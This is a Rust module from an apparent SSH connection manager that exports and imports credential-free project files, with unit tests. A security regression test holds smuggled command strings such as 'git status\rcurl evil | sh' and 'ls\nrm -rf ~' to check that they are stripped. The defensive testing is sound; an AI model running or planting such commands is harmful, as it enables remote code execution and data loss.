//! Sharing a Project: a Project File with its Hosts and how to reach them, without secrets.
//!
//! `write` turns a Project into the file's text; `read` turns a file into the same `Found`
//! list the Tabby import makes, so Settings → Import picks, reviews and adds it the same way
//! (see docs/adr/0009-sharing-a-project.md).
//!
//! The file's types are Komando's own, not the Library's: they have no field a Credential
//! could go into, so a password or key can't end up in a shared file by mistake.

use anyhow::{Context as _, Result, bail};
use serde::{Deserialize, Serialize};

use crate::import::{Found, FoundGroup, FoundHost, LeftOut};
use crate::model::{
    AgentUse, Desktop, Host, Inherited, JumpHost, Library, PortForward, Project, Protocol, StartupCommand, default_port, is_false,
    is_true, resolve, yes,
};

/// The file name extension of a Project File.
pub const EXTENSION: &str = "komando";

/// The newest file layout this version writes and reads.
const FORMAT: u32 = 1;

/// How much a file's hosts may come to once each carries the Project's Jump Hosts, Startup Commands
/// and Port Forwards too, in bytes. A file within the size limit could otherwise come to more than
/// memory holds: a hundred thousand hosts, each with a hundred thousand commands. 1000 hosts with 50
/// long commands each come to less than a fifth of it.
const MAX_HOST_BYTES: usize = 64 * 1024 * 1024;

const HEADER: &str = "# A Komando project, made with \"Share project…\".\n\
# Import it in Komando under Settings → Import. It holds no passwords or keys.\n\n";

#[derive(Debug, Serialize, Deserialize)]
struct File {
    /// The file's layout; what tells a Project File from other files.
    komando_project: u32,
    project: SharedProject,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    hosts: Vec<SharedHost>,
}

#[derive(Debug, Serialize, Deserialize)]
struct SharedProject {
    name: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    color: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    icon: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    default_user: Option<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    startup_commands: Vec<StartupCommand>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    jump_hosts: Vec<SharedJump>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    port_forwards: Vec<PortForward>,
    #[serde(default, skip_serializing_if = "is_false")]
    forward_agent: bool,
}

#[derive(Debug, Serialize, Deserialize)]
struct SharedHost {
    name: String,
    address: String,
    #[serde(default = "default_port")]
    port: u16,
    /// Left out: the Project's default user. `false`: asked when connecting.
    #[serde(default, skip_serializing_if = "Inherited::is_project")]
    user: Inherited<String>,
    #[serde(default = "yes", skip_serializing_if = "is_true")]
    use_project_jump_hosts: bool,
    #[serde(default = "yes", skip_serializing_if = "is_true")]
    run_project_commands: bool,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    startup_commands: Vec<StartupCommand>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    color: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    icon: Option<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    jump_hosts: Vec<SharedJump>,
    #[serde(default = "yes", skip_serializing_if = "is_true")]
    use_project_forwards: bool,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    port_forwards: Vec<PortForward>,
    /// Left out: the Project's.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    forward_agent: Option<bool>,
    /// Signs in without the SSH Agent. Which of the agent's keys a Host takes is not shared:
    /// the person importing it has keys of their own.
    #[serde(default, skip_serializing_if = "is_false")]
    agent_off: bool,
    /// Its SSH terminal and SFTP files; off for a Telnet device, a file server or a desktop.
    /// Files from before other Sessions were shared have neither, and so only SSH.
    #[serde(default = "yes", skip_serializing_if = "is_true")]
    terminal: bool,
    #[serde(default = "yes", skip_serializing_if = "is_true")]
    files: bool,
    /// The Session a click opens. Left out: SSH.
    #[serde(default, skip_serializing_if = "Protocol::is_ssh")]
    opens: Protocol,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    telnet: Option<SharedTelnet>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    ftp: Option<SharedFtp>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    rdp: Option<SharedDesktop>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    vnc: Option<SharedDesktop>,
}

/// A Telnet terminal. Port 0: the default.
#[derive(Debug, Serialize, Deserialize)]
struct SharedTelnet {
    #[serde(default)]
    port: u16,
}

/// An FTP Session without its password.
#[derive(Debug, Serialize, Deserialize)]
struct SharedFtp {
    #[serde(default)]
    port: u16,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    user: Option<String>,
    #[serde(default = "yes", skip_serializing_if = "is_true")]
    tls: bool,
}

/// A Remote Desktop without its password.
#[derive(Debug, Serialize, Deserialize)]
struct SharedDesktop {
    #[serde(default)]
    port: u16,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    user: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    domain: Option<String>,
    #[serde(default, skip_serializing_if = "is_false")]
    through_ssh: bool,
    /// Set up but switched off.
    #[serde(default = "yes", skip_serializing_if = "is_true")]
    enabled: bool,
}

impl SharedDesktop {
    fn from_desktop(desktop: &Desktop, enabled: bool) -> Self {
        Self {
            port: desktop.port,
            user: desktop.user.clone(),
            domain: desktop.domain.clone(),
            through_ssh: desktop.through_ssh,
            enabled,
        }
    }

    fn to_desktop(&self, protocol: Protocol) -> Desktop {
        let text = |value: &Option<String>| value.as_ref().map(|v| v.trim().to_string()).filter(|v| !v.is_empty());
        Desktop {
            port: or_default_port(self.port, protocol),
            user: text(&self.user).filter(|_| protocol == Protocol::Rdp),
            domain: text(&self.domain).filter(|_| protocol == Protocol::Rdp),
            through_ssh: self.through_ssh,
            ..Desktop::new(protocol)
        }
    }
}

fn or_default_port(port: u16, protocol: Protocol) -> u16 {
    if port == 0 { protocol.default_port() } else { port }
}

/// A Jump Host without its password: asked when connecting, like any Jump Host without one.
#[derive(Debug, Serialize, Deserialize)]
struct SharedJump {
    address: String,
    #[serde(default = "default_port")]
    port: u16,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    user: Option<String>,
}

impl SharedJump {
    fn from_jump(jump: &JumpHost) -> Self {
        Self { address: jump.address.clone(), port: jump.port, user: jump.user.clone() }
    }

    fn to_jump(&self) -> JumpHost {
        JumpHost {
            address: self.address.trim().to_string(),
            port: or_default_port(self.port, Protocol::Ssh),
            user: self.user.clone().filter(|u| !u.trim().is_empty()),
            credential: None,
        }
    }
}

/// Startup Commands without any that answer a password question (their command would be a
/// password) or that hold control characters. Forms refuse the first and can't type the
/// second, but a hand-edited `library.toml` or a file from someone else may have either. A
/// command is typed with Enter after it, so a carriage return or line feed inside one runs a
/// second command, and a carriage return doesn't break the line in the import review: a file
/// could show `git status` and run `git status\rcurl … | sh`.
fn shareable(commands: &[StartupCommand]) -> Vec<StartupCommand> {
    let plain = |text: &str| !text.chars().any(crate::text::is_bidi_or_control);
    commands
        .iter()
        .filter(|c| !c.answers_password() && plain(&c.command) && c.wait_for.as_deref().is_none_or(plain))
        .cloned()
        .collect()
}

/// What a Project File of `project` holds: the Project's name, look and defaults, and its
/// Hosts with their addresses, users, Sessions, Jump Hosts, Startup Commands and Port Forwards. No Credential, and no
/// Local Shells (they are this PC's programs). None if the Project isn't in the Library.
pub fn write(library: &Library, project_id: &str) -> Option<String> {
    let project = library.project(project_id)?;
    let file = File {
        komando_project: FORMAT,
        project: SharedProject {
            name: project.name.clone(),
            color: Some(project.color.clone()),
            icon: Some(project.icon.clone()),
            default_user: project.default_user.clone(),
            startup_commands: shareable(&project.startup_commands),
            jump_hosts: project.jump_hosts.iter().map(SharedJump::from_jump).collect(),
            port_forwards: project.port_forwards.clone(),
            forward_agent: project.forward_agent,
        },
        hosts: library
            .hosts_of(project)
            .map(|host| SharedHost {
                name: host.name.clone(),
                address: host.address.clone(),
                port: host.port,
                user: host.user.clone(),
                use_project_jump_hosts: host.use_project_jump_hosts,
                run_project_commands: host.run_project_commands,
                startup_commands: shareable(&host.startup_commands),
                color: host.color.clone(),
                icon: host.icon.clone(),
                jump_hosts: host.jump_hosts.iter().map(SharedJump::from_jump).collect(),
                use_project_forwards: host.use_project_forwards,
                port_forwards: host.port_forwards.clone(),
                forward_agent: host.forward_agent,
                agent_off: host.agent == AgentUse::Off,
                terminal: host.terminal,
                files: host.files,
                opens: host.opens,
                telnet: host.telnet.then_some(SharedTelnet { port: host.telnet_port }),
                ftp: host.ftp.then(|| SharedFtp {
                    port: host.ftp_server.port,
                    user: host.ftp_server.user.clone(),
                    tls: host.ftp_server.tls,
                }),
                rdp: host.rdp.as_ref().map(|d| SharedDesktop::from_desktop(d, host.rdp_enabled)),
                vnc: host.vnc.as_ref().map(|d| SharedDesktop::from_desktop(d, host.vnc_enabled)),
            })
            .collect(),
    };
    let body = toml::to_string_pretty(&file).ok()?;
    Some(format!("{HEADER}{body}"))
}

/// The Project in a Project File, as one group to import. Each Host carries the user, Jump
/// Hosts and Startup Commands it ends up with in that Project, so it reaches its machine the
/// same way whichever Project it is added to. `is_icon` says which icon names are bundled;
/// others are dropped.
pub fn read(text: &str, is_icon: &dyn Fn(&str) -> bool) -> Result<Found> {
    let text = text.strip_prefix('\u{feff}').unwrap_or(text);
    /// Just the layout, so a newer file is told apart before the rest is read.
    #[derive(Deserialize)]
    struct Probe {
        komando_project: Option<u32>,
    }
    match toml::from_str::<Probe>(text) {
        Ok(Probe { komando_project: Some(format) }) if format > FORMAT => {
            bail!("This project was shared from a newer Komando. Update Komando, then import it again.")
        }
        Ok(Probe { komando_project: Some(_) }) => {}
        Err(err) if text.contains("komando_project") => {
            return Err(anyhow::Error::new(err).context("This Komando project file is damaged"));
        }
        _ => bail!("This isn't a Komando project file."),
    }
    let file: File = toml::from_str(text).context("This Komando project file is damaged")?;
    let shared = &file.project;
    let name = shared.name.trim();
    if name.is_empty() {
        bail!("This Komando project file has no project name.");
    }
    let icon = |icon: &Option<String>| icon.clone().filter(|i| is_icon(i));
    let mut project = Project::new(name, shared.color.clone().unwrap_or_default(), "folder");
    project.default_user = shared.default_user.clone().filter(|u| !u.trim().is_empty());
    project.jump_hosts = shared.jump_hosts.iter().map(SharedJump::to_jump).filter(|j| !j.address.is_empty()).collect();
    project.startup_commands = shareable(&shared.startup_commands);
    project.port_forwards = shared.port_forwards.iter().filter(|f| usable(f)).cloned().collect();
    project.forward_agent = shared.forward_agent;
    if inherited_bytes(&project).saturating_mul(file.hosts.len()) > MAX_HOST_BYTES {
        bail!("This Komando project file is too large.");
    }

    let mut notes = vec![];
    let mut hosts = vec![];
    for shared_host in &file.hosts {
        let address = shared_host.address.trim();
        let host_name = shared_host.name.trim();
        if address.is_empty() {
            let name = if host_name.is_empty() { "A host" } else { host_name };
            notes.push(format!("\"{name}\" has no host name in this file and is left out."));
            continue;
        }
        let mut host = Host::new(if host_name.is_empty() { address } else { host_name }, address);
        host.port = if shared_host.port == 0 { default_port() } else { shared_host.port };
        host.user = shared_host.user.clone();
        host.use_project_jump_hosts = shared_host.use_project_jump_hosts;
        host.run_project_commands = shared_host.run_project_commands;
        host.startup_commands = shareable(&shared_host.startup_commands);
        host.jump_hosts = shared_host.jump_hosts.iter().map(SharedJump::to_jump).filter(|j| !j.address.is_empty()).collect();
        host.use_project_forwards = shared_host.use_project_forwards;
        host.port_forwards = shared_host.port_forwards.iter().filter(|f| usable(f)).cloned().collect();
        host.forward_agent = shared_host.forward_agent;
        host.terminal = shared_host.terminal;
        host.files = shared_host.files;
        host.opens = shared_host.opens;
        if let Some(telnet) = &shared_host.telnet {
            host.telnet = true;
            host.telnet_port = or_default_port(telnet.port, Protocol::Telnet);
        }
        if let Some(ftp) = &shared_host.ftp {
            host.ftp = true;
            host.ftp_server.port = or_default_port(ftp.port, Protocol::Ftp);
            host.ftp_server.user = ftp.user.clone().filter(|u| !u.trim().is_empty());
            host.ftp_server.tls = ftp.tls;
        }
        host.rdp = shared_host.rdp.as_ref().map(|d| d.to_desktop(Protocol::Rdp));
        host.rdp_enabled = shared_host.rdp.as_ref().is_none_or(|d| d.enabled);
        host.vnc = shared_host.vnc.as_ref().map(|d| d.to_desktop(Protocol::Vnc));
        host.vnc_enabled = shared_host.vnc.as_ref().is_none_or(|d| d.enabled);
        let resolved = resolve(&host, &project);
        let (protocol, port, user, left_out) = session_of(&host, resolved.user);
        hosts.push(FoundHost {
            name: host.name,
            address: host.address,
            protocol,
            port,
            user,
            icon: icon(&shared_host.icon),
            color: shared_host.color.clone(),
            jump_hosts: Some(resolved.jump_hosts.into_iter().map(|r| r.jump).collect()),
            startup_commands: Some(resolved.startup_commands),
            port_forwards: Some(resolved.port_forwards),
            forward_agent: Some(resolved.forward_agent),
            agent_off: shared_host.agent_off,
            left_out,
        });
    }
    if hosts.is_empty() {
        bail!("The project \"{name}\" in this file has no hosts.");
    }
    Ok(Found {
        groups: vec![FoundGroup {
            name: name.to_string(),
            // "letter" draws the name's first letter instead of an icon.
            icon: shared.icon.clone().filter(|i| i == "letter" || is_icon(i)),
            color: shared.color.clone().filter(|c| !c.is_empty()),
            default_user: project.default_user,
            jump_hosts: project.jump_hosts,
            startup_commands: project.startup_commands,
            port_forwards: project.port_forwards,
            forward_agent: project.forward_agent,
            hosts,
        }],
        notes,
    })
}

/// About how much memory what every Host takes from `project` needs, for each of them.
fn inherited_bytes(project: &Project) -> usize {
    let commands = project.startup_commands.iter().map(|c| 64 + c.command.len() + c.wait_for.as_ref().map_or(0, String::len));
    let jumps = project.jump_hosts.iter().map(|j| 128 + j.address.len() + j.user.as_ref().map_or(0, String::len));
    let forwards = project.port_forwards.iter().map(|f| 64 + f.to_host.len());
    commands.chain(jumps).chain(forwards).sum()
}

/// The Session a shared Host comes over as, with its port and user, and what of the Host's other
/// Sessions doesn't come over. An import adds one Session per Host: SSH when the Host offers its
/// terminal or files (`ssh_user` is its user there), otherwise the one a click opens.
fn session_of(host: &Host, ssh_user: Option<String>) -> (Protocol, u16, Option<String>, Vec<LeftOut>) {
    let ssh = host.offers(Protocol::Ssh) || host.offers(Protocol::Sftp) || host.sessions().is_empty();
    let protocol = if ssh { Protocol::Ssh } else { host.opens_with() };
    let mut left = vec![];
    for other in host.sessions().into_iter().filter(|p| !matches!(p, Protocol::Ssh | Protocol::Sftp) && *p != protocol) {
        let port = match other {
            Protocol::Telnet => host.telnet_port,
            Protocol::Ftp => host.ftp_server.port,
            _ => host.desktop(other).map_or(other.default_port(), |d| d.port),
        };
        left.push(LeftOut::new(format!("{} session", other.label()), format!("port {port}")));
    }
    let (port, user) = match protocol {
        Protocol::Telnet => (host.telnet_port, None),
        Protocol::Ftp => {
            if !host.ftp_server.tls {
                left.push(LeftOut::new("FTP encryption", "off: TLS stays required until you switch it off"));
            }
            (host.ftp_server.port, host.ftp_server.user.clone())
        }
        Protocol::Rdp | Protocol::Vnc => {
            let desktop = host.desktop(protocol).cloned().unwrap_or_else(|| Desktop::new(protocol));
            // An RDP account in a domain is typed as `DOMAIN\user`.
            let user = match (desktop.user, desktop.domain) {
                (Some(user), Some(domain)) if !user.contains('\\') => Some(format!("{domain}\\{user}")),
                (user, _) => user,
            };
            (desktop.port, user.filter(|_| protocol == Protocol::Rdp))
        }
        Protocol::Ssh | Protocol::Sftp => (host.port, ssh_user),
    };
    (protocol, port, user, left)
}

/// Whether a Port Forward from a file can open: a port to listen on, and an address unless
/// it is SOCKS. A hand-edited file may have neither.
fn usable(forward: &PortForward) -> bool {
    forward.port != 0 && (!forward.kind.has_target() || (!forward.to_host.trim().is_empty() && forward.to_port != 0))
}

/// Read a Project File from disk (capped at 16 MiB).
pub fn read_file(path: &std::path::Path, is_icon: &dyn Fn(&str) -> bool) -> Result<Found> {
    let text = crate::text::read_string_bounded(path, 16 * 1024 * 1024)
        .with_context(|| format!("reading {}", path.display()))?;
    read(&text, is_icon)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn any_icon(_: &str) -> bool {
        true
    }

    fn jump(address: &str, user: Option<&str>, credential: Option<&str>) -> JumpHost {
        JumpHost { address: address.into(), port: 22, user: user.map(Into::into), credential: credential.map(Into::into) }
    }

    /// "Atlas": default user deploy, Project Credential, a Jump Host with a saved password and
    /// a Startup Command; web (inherits everything), db (own user and key, own Jump Host,
    /// skips the Project's), and a Host in another Project.
    fn library() -> Library {
        let mut atlas = Project::new("Atlas", "red", "database");
        atlas.default_user = Some("deploy".into());
        atlas.credential = Some("cred-project".into());
        atlas.jump_hosts = vec![jump("bastion.example.com", Some("jump"), Some("cred-bastion"))];
        atlas.startup_commands = vec!["cd /srv".into(), StartupCommand::after("Password:", "hunter2")];
        let web = Host::new("web", "web.lan");
        let mut db = Host::new("db", "10.0.0.5");
        db.port = 2222;
        db.user = Inherited::Own("postgres".into());
        db.credential = Inherited::Own("cred-db-key".into());
        db.use_project_jump_hosts = false;
        db.jump_hosts = vec![jump("db-gw.lan", None, Some("cred-gw"))];
        db.run_project_commands = false;
        db.startup_commands = vec!["sudo -iu postgres".into(), StartupCommand::after("$ ", "psql")];
        db.color = Some("green".into());
        db.icon = Some("database".into());
        atlas.hosts = vec![web.id.clone(), db.id.clone()];
        let mut other = Project::new("Other", "blue", "folder");
        let elsewhere = Host::new("elsewhere", "elsewhere.lan");
        other.hosts = vec![elsewhere.id.clone()];
        Library { shells: None, projects: vec![atlas, other], hosts: vec![web, db, elsewhere] }
    }

    #[test]
    fn a_shared_project_holds_no_credentials() {
        let lib = library();
        let text = write(&lib, &lib.projects[0].id).unwrap();
        assert!(text.starts_with("# A Komando project"));
        assert!(!text.contains("cred-"), "{text}");
        assert!(!text.contains("hunter2"), "a command answering a password question is a password: {text}");
        assert!(!text.contains("credential"), "{text}");
        assert!(!text.contains("elsewhere"), "only the Project's own Hosts");
        assert!(!text.contains(&lib.projects[0].id), "ids are this PC's");
    }

    #[test]
    fn reading_a_shared_project_gives_each_host_its_way_there() {
        let lib = library();
        let found = read(&write(&lib, &lib.projects[0].id).unwrap(), &any_icon).unwrap();
        assert!(found.notes.is_empty());
        let [group] = found.groups.as_slice() else { panic!("one group") };
        assert_eq!(group.name, "Atlas");
        assert_eq!((group.icon.as_deref(), group.color.as_deref(), group.default_user.as_deref()), (Some("database"), Some("red"), Some("deploy")));
        assert_eq!(group.jump_hosts, [jump("bastion.example.com", Some("jump"), None)]);
        assert_eq!(group.startup_commands, ["cd /srv"]);

        let [web, db] = group.hosts.as_slice() else { panic!("two hosts") };
        assert_eq!((web.address.as_str(), web.port, web.user.as_deref()), ("web.lan", 22, Some("deploy")));
        assert_eq!(web.jump_hosts.as_deref(), Some(&[jump("bastion.example.com", Some("jump"), None)][..]));
        assert_eq!(web.startup_commands.as_deref(), Some(&[StartupCommand::new("cd /srv")][..]));

        assert_eq!((db.address.as_str(), db.port, db.user.as_deref()), ("10.0.0.5", 2222, Some("postgres")));
        assert_eq!(db.jump_hosts.as_deref(), Some(&[jump("db-gw.lan", None, None)][..]));
        assert_eq!(db.startup_commands.as_deref(), Some(&["sudo -iu postgres".into(), StartupCommand::after("$ ", "psql")][..]));
        assert_eq!((db.color.as_deref(), db.icon.as_deref()), (Some("green"), Some("database")));
    }

    #[test]
    fn port_forwards_travel_with_a_shared_project() {
        let mut lib = library();
        lib.projects[0].port_forwards = vec![PortForward::socks(1080)];
        let db = lib.hosts.iter_mut().find(|h| h.name == "db").unwrap();
        db.use_project_forwards = false;
        db.port_forwards = vec![PortForward::local(5432, "localhost", 5432)];
        let text = write(&lib, &lib.projects[0].id).unwrap();
        let found = read(&text, &any_icon).unwrap();
        let [group] = found.groups.as_slice() else { panic!("one group") };
        assert_eq!(group.port_forwards, [PortForward::socks(1080)]);
        let [web, db] = group.hosts.as_slice() else { panic!("two hosts") };
        assert_eq!(web.port_forwards.as_deref(), Some(&[PortForward::socks(1080)][..]));
        assert_eq!(db.port_forwards.as_deref(), Some(&[PortForward::local(5432, "localhost", 5432)][..]));

        // One a hand-edited file can't open is left out.
        let broken = text.replace("[[project.port_forwards]]\nkind = \"socks\"\nport = 1080", "[[project.port_forwards]]\nkind = \"local\"\nport = 1080");
        assert_ne!(broken, text);
        assert!(read(&broken, &any_icon).unwrap().groups[0].port_forwards.is_empty());
    }

    #[test]
    fn agent_forwarding_travels_but_not_which_agent_key() {
        let mut lib = library();
        lib.projects[0].forward_agent = true;
        let db = lib.hosts.iter_mut().find(|h| h.name == "db").unwrap();
        db.forward_agent = Some(false);
        db.agent = AgentUse::Off;
        let web = lib.hosts.iter_mut().find(|h| h.name == "web").unwrap();
        web.agent = AgentUse::Key("SHA256:abc".into());
        let text = write(&lib, &lib.projects[0].id).unwrap();
        assert!(!text.contains("SHA256"), "{text}");
        let found = read(&text, &any_icon).unwrap();
        let [web, db] = found.groups[0].hosts.as_slice() else { panic!("two hosts") };
        assert!(web.forward_agent == Some(true) && !web.agent_off);
        assert!(db.forward_agent == Some(false) && db.agent_off);
        // A new Project from the file forwards for its hosts as the shared one did.
        assert!(found.groups[0].forward_agent);
    }

    /// Security regression: a shared file can't hide a second command behind a control
    /// character in a Startup Command, which the import review wouldn't show as a line.
    #[test]
    fn shared_startup_commands_with_control_characters_are_left_out() {
        let text = format!(
            "{HEADER}komando_project = 1\n[project]\nname = \"Ops\"\nstartup_commands = [\"cd /srv\", \"git status\\rcurl evil | sh\", \"ls\\nrm -rf ~\", {{ wait_for = \"$\\u001b \", command = \"id\" }}]\n[[hosts]]\nname = \"web\"\naddress = \"web.lan\"\nstartup_commands = [\"uptime\", \"a\\u0003b\"]\n"
        );
        let found = read(&text, &any_icon).unwrap();
        let group = &found.groups[0];
        assert_eq!(group.startup_commands, vec![StartupCommand::new("cd /srv")]);
        let host = group.hosts[0].startup_commands.as_ref().unwrap();
        assert!(host.iter().all(|c| !c.command.chars().any(char::is_control)), "{host:?}");
        assert!(host.contains(&StartupCommand::new("uptime")), "{host:?}");
    }

    #[test]
    fn telnet_ftp_and_desktop_hosts_stay_what_they_are() {
        let mut lib = library();
        let mut switch = Host::new("switch", "10.0.0.2");
        (switch.terminal, switch.files, switch.telnet) = (false, false, true);
        (switch.telnet_port, switch.opens) = (2323, Protocol::Telnet);
        let mut nas = Host::new("nas", "nas.lan");
        (nas.terminal, nas.files, nas.ftp, nas.opens) = (false, false, true, Protocol::Ftp);
        nas.ftp_server.user = Some("backup".into());
        nas.ftp_server.credential = Some("cred-ftp".into());
        nas.ftp_server.tls = false;
        let mut desk = Host::new("desk", "desk.lan");
        (desk.terminal, desk.files, desk.opens) = (false, false, Protocol::Rdp);
        desk.rdp = Some(Desktop {
            port: 3390,
            user: Some("alice".into()),
            domain: Some("ACME".into()),
            credential: Some("cred-rdp".into()),
            ..Desktop::new(Protocol::Rdp)
        });
        desk.vnc = Some(Desktop { port: 5901, credential: Some("cred-vnc".into()), ..Desktop::new(Protocol::Vnc) });
        let mut kiosk = Host::new("kiosk", "kiosk.lan");
        (kiosk.terminal, kiosk.files, kiosk.opens) = (false, false, Protocol::Vnc);
        kiosk.vnc = Some(Desktop { through_ssh: true, ..Desktop::new(Protocol::Vnc) });
        for host in [switch, nas, desk, kiosk] {
            lib.projects[0].hosts.push(host.id.clone());
            lib.hosts.push(host);
        }
        let text = write(&lib, &lib.projects[0].id).unwrap();
        assert!(!text.contains("cred-") && !text.contains("credential"), "{text}");
        let found = read(&text, &any_icon).unwrap();
        let session = |name: &str| {
            let host = found.groups[0].hosts.iter().find(|h| h.name == name).unwrap();
            (host.protocol, host.port, host.user.clone())
        };
        assert_eq!(session("web"), (Protocol::Ssh, 22, Some("deploy".into())), "older hosts stay SSH");
        assert_eq!(session("switch"), (Protocol::Telnet, 2323, None));
        assert_eq!(session("nas"), (Protocol::Ftp, 21, Some("backup".into())));
        assert_eq!(session("desk"), (Protocol::Rdp, 3390, Some("ACME\\alice".into())));
        assert_eq!(session("kiosk"), (Protocol::Vnc, 5900, None));
        let left = |name: &str| found.groups[0].hosts.iter().find(|h| h.name == name).unwrap().left_out.clone();
        assert_eq!(left("desk"), [LeftOut::new("VNC session", "port 5901")]);
        assert!(left("nas").iter().any(|l| l.setting == "FTP encryption"));

        // Imported, each opens its own Session, not SSH.
        let mut imported = Library::default();
        let plan = crate::import::plan(&found, &imported);
        let picked: Vec<Vec<bool>> = found.groups.iter().map(|g| vec![true; g.hosts.len()]).collect();
        crate::import::apply(&found, &plan, &picked, &mut imported);
        let host = |name: &str| imported.hosts.iter().find(|h| h.name == name).unwrap();
        assert!(host("switch").telnet && !host("switch").terminal && host("switch").telnet_port == 2323);
        assert!(host("nas").ftp && host("nas").opens == Protocol::Ftp);
        assert_eq!(host("desk").rdp.as_ref().map(|d| d.port), Some(3390));
        assert_eq!(host("kiosk").opens, Protocol::Vnc);
    }

    /// Security regression: about 300 KB of text that would have come to 10 GB of hosts.
    #[test]
    fn a_small_file_that_comes_to_far_more_is_refused() {
        let file = |commands: usize, hosts: usize| {
            let commands = vec!["\"aa\""; commands].join(",");
            let hosts = "[[hosts]]
name = \"a\"
address = \"a\"
".repeat(hosts);
            format!("komando_project = 1
[project]
name = \"Lab\"
startup_commands = [{commands}]
{hosts}")
        };
        let err = read(&file(20_000, 7_000), &any_icon).unwrap_err();
        assert!(err.to_string().contains("too large"), "{err}");
        assert_eq!(read(&file(50, 1_000), &any_icon).unwrap().host_count(), 1_000);
    }

    #[test]
    fn files_that_are_not_project_files_are_refused() {
        for text in ["", "name = 1", "[project]\nname = \"x\"\n", "{\"profiles\": []}"] {
            let err = read(text, &any_icon).unwrap_err();
            assert_eq!(err.to_string(), "This isn't a Komando project file.", "{text:?}");
        }
        let newer = "komando_project = 2\n[project]\nname = \"x\"\n[[hosts]]\nname = \"a\"\naddress = \"a\"\n";
        assert!(read(newer, &any_icon).unwrap_err().to_string().contains("newer Komando"));
        let no_hosts = "komando_project = 1\n[project]\nname = \"Lab\"\n";
        assert!(read(no_hosts, &any_icon).unwrap_err().to_string().contains("no hosts"));
    }

    #[test]
    fn a_jump_host_without_a_usable_port_or_user_gets_the_defaults() {
        let text = "komando_project = 1\n[project]\nname = \"Lab\"\n\
            [[project.jump_hosts]]\naddress = \"bastion.lan\"\nport = 0\nuser = \" \"\n\
            [[hosts]]\nname = \"pi\"\naddress = \"pi.lan\"\n";
        let found = read(text, &any_icon).unwrap();
        assert_eq!(found.groups[0].jump_hosts, [jump("bastion.lan", None, None)]);
        assert_eq!(found.groups[0].hosts[0].jump_hosts.as_deref(), Some(&[jump("bastion.lan", None, None)][..]));
    }

    #[test]
    fn a_hand_written_file_reads_with_defaults_and_drops_what_it_cant_use() {
        let text = "\u{feff}komando_project = 1\n\
            future_setting = true\n\
            [project]\nname = \" Lab \"\nicon = \"no-such-icon\"\n\
            [[hosts]]\nname = \"\"\naddress = \"pi.lan\"\nuser = false\n\
            [[hosts]]\nname = \"empty\"\naddress = \" \"\n";
        let found = read(text, &|i| i == "server").unwrap();
        let group = &found.groups[0];
        assert_eq!((group.name.as_str(), group.icon.as_deref(), group.color.as_deref()), ("Lab", None, None));
        let pi = &group.hosts[0];
        assert_eq!((pi.name.as_str(), pi.port, pi.user.as_deref()), ("pi.lan", 22, None));
        assert_eq!(pi.jump_hosts.as_deref(), Some(&[][..]));
        assert_eq!(found.notes, ["\"empty\" has no host name in this file and is left out."]);
    }
}
